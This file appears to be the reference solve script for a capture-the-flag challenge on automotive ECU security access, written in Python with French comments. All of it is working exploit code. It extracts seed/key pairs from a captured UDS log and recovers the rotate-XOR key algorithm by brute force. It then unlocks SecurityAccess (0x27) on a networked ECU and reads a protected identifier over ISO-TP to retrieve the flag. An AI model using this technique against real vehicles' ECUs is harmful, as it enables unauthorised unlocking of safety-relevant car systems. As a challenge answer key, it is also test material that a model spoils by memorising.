#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit de reference - ecu-27a.

Chaine :
  1. parser public/capture-uds.log, extraire les couples (seed, key) legitimes ;
  2. reconstruire (r, C) de l'algo  key = rotl32(seed XOR C, r)  de facon
     deterministe sur les 32 rotations (2 couples suffisent, le 3e confirme) ;
  3. se connecter a l'ECU live, requestSeed (0x27 01), calculer la cle,
     sendKey (0x27 02) -> 67 02 ;
  4. ReadDataByIdentifier 0x22 F1 A0, reassembler la reponse ISO-TP multi-trame
     (FF + FC + CF) -> ESPILON{...}.

Usage :  python3 solve/solve.py [host] [port] [capture]
100% stdlib.  Cree par Espilon.
"""
import os
import re
import socket
import sys

TESTER_ID = 0x7E0
ECU_ID = 0x7E8


def rotl32(v, r):
    r &= 31
    return ((v << r) | (v >> (32 - r))) & 0xFFFFFFFF


def rotr32(v, r):
    r &= 31
    return ((v >> r) | (v << (32 - r))) & 0xFFFFFFFF


# ---------- 1. parser la capture -> couples (seed, key) ----------
def parse_capture(path):
    seeds, keys = [], []
    pat = re.compile(r"([0-9A-Fa-f]{3})#([0-9A-Fa-f]+)")
    for line in open(path):
        m = pat.search(line)
        if not m:
            continue
        cid = int(m.group(1), 16)
        data = bytes.fromhex(m.group(2))
        if len(data) < 1:
            continue
        # Single Frame uniquement pour seed/key (SF = 0x0L)
        pci = (data[0] >> 4) & 0xF
        if pci != 0x0:
            continue
        length = data[0] & 0xF
        uds = data[1:1 + length]
        if cid == ECU_ID and len(uds) >= 6 and uds[0] == 0x67 and uds[1] == 0x01:
            seeds.append(int.from_bytes(uds[2:6], "big"))
        elif cid == TESTER_ID and len(uds) >= 6 and uds[0] == 0x27 and uds[1] == 0x02:
            keys.append(int.from_bytes(uds[2:6], "big"))
    pairs = list(zip(seeds, keys))
    return pairs


# ---------- 2. reconstruire (r, C) ----------
def recover(pairs):
    assert len(pairs) >= 2, "il faut au moins 2 couples"
    (s0, k0), (s1, k1) = pairs[0], pairs[1]
    cands = []
    for r in range(32):
        c = s0 ^ rotr32(k0, r)
        if (s1 ^ rotr32(k1, r)) == c:
            cands.append((r, c))
    # desambiguisation par tous les couples restants
    good = []
    for r, c in cands:
        if all(rotl32(s ^ c, r) == k for s, k in pairs):
            good.append((r, c))
    assert len(good) == 1, "reconstruction ambigue: %r" % good
    return good[0]


# ---------- transport CAN-over-TCP + ISO-TP ----------
class Ecu:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=10)
        self.s.settimeout(10)
        self.buf = b""

    def _read_line(self):
        while b"\n" not in self.buf:
            chunk = self.s.recv(4096)
            if not chunk:
                raise EOFError("ecu closed")
            self.buf += chunk
        line, _, self.buf = self.buf.partition(b"\n")
        return line.strip()

    def _read_frame(self):
        while True:
            line = self._read_line().decode("ascii", "replace")
            if "#" not in line:
                continue
            idp, _, datap = line.partition("#")
            can_id = int(idp, 16)
            data = bytes.fromhex(datap)
            if can_id == ECU_ID:
                return data

    def _send_frame(self, data):
        payload = bytes(data[:8]).ljust(8, b"\x00")
        self.s.sendall(("%03X#%s\n" % (TESTER_ID, payload.hex().upper())).encode())

    def request(self, uds):
        """Envoie un message UDS (SF, <=7 octets) et reassemble la reponse ISO-TP."""
        assert len(uds) <= 7
        self._send_frame(bytes([len(uds)]) + uds)
        data = self._read_frame()
        pci = (data[0] >> 4) & 0xF
        if pci == 0x0:
            length = data[0] & 0xF
            return data[1:1 + length]
        if pci == 0x1:
            length = ((data[0] & 0xF) << 8) | data[1]
            payload = bytearray(data[2:8])
            # Flow Control CTS
            self._send_frame(bytes([0x30, 0x00, 0x00]))
            expected = 1
            while len(payload) < length:
                cf = self._read_frame()
                if ((cf[0] >> 4) & 0xF) != 0x2:
                    raise ValueError("CF attendu")
                payload += cf[1:8]
                expected += 1
            return bytes(payload[:length])
        raise ValueError("PCI inattendu: %02X" % data[0])

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9027
    here = os.path.dirname(os.path.abspath(__file__))
    cap = sys.argv[3] if len(sys.argv) > 3 else os.path.join(here, "..", "public", "capture-uds.log")

    pairs = parse_capture(cap)
    print("[*] couples (seed, key) extraits de la capture :")
    for s, k in pairs:
        print("      seed=%08X  key=%08X" % (s, k))
    r, c = recover(pairs)
    print("[+] algorithme reconstruit : key = rotl32(seed XOR %#010x, %d)" % (c, r))

    ecu = Ecu(host, port)
    try:
        # requestSeed
        resp = ecu.request(bytes([0x27, 0x01]))
        assert resp[0] == 0x67 and resp[1] == 0x01, "reponse seed inattendue: %s" % resp.hex()
        seed = int.from_bytes(resp[2:6], "big")
        print("[*] seed live = %08X" % seed)
        key = rotl32(seed ^ c, r)
        print("[*] key calculee = %08X" % key)
        # sendKey
        resp = ecu.request(bytes([0x27, 0x02]) + key.to_bytes(4, "big"))
        assert resp[:2] == bytes([0x67, 0x02]), "unlock refuse: %s" % resp.hex()
        print("[+] SecurityAccess deverrouille (67 02)")
        # ReadDID flag
        resp = ecu.request(bytes([0x22, 0xF1, 0xA0]))
        assert resp[:3] == bytes([0x62, 0xF1, 0xA0]), "ReadDID refuse: %s" % resp.hex()
        flag = resp[3:].decode("utf-8", "replace")
        print("[+] DID 0xF1A0 (reassemble ISO-TP multi-trame) :")
    finally:
        ecu.close()

    m = re.search(r"[A-Za-z0-9_]+\{[^}]*\}", flag)
    if m:
        print("\n[+] FLAG:", m.group(0))
        sys.exit(0)
    print("[-] flag non trouve, brut =", flag)
    sys.exit(1)


if __name__ == "__main__":
    main()
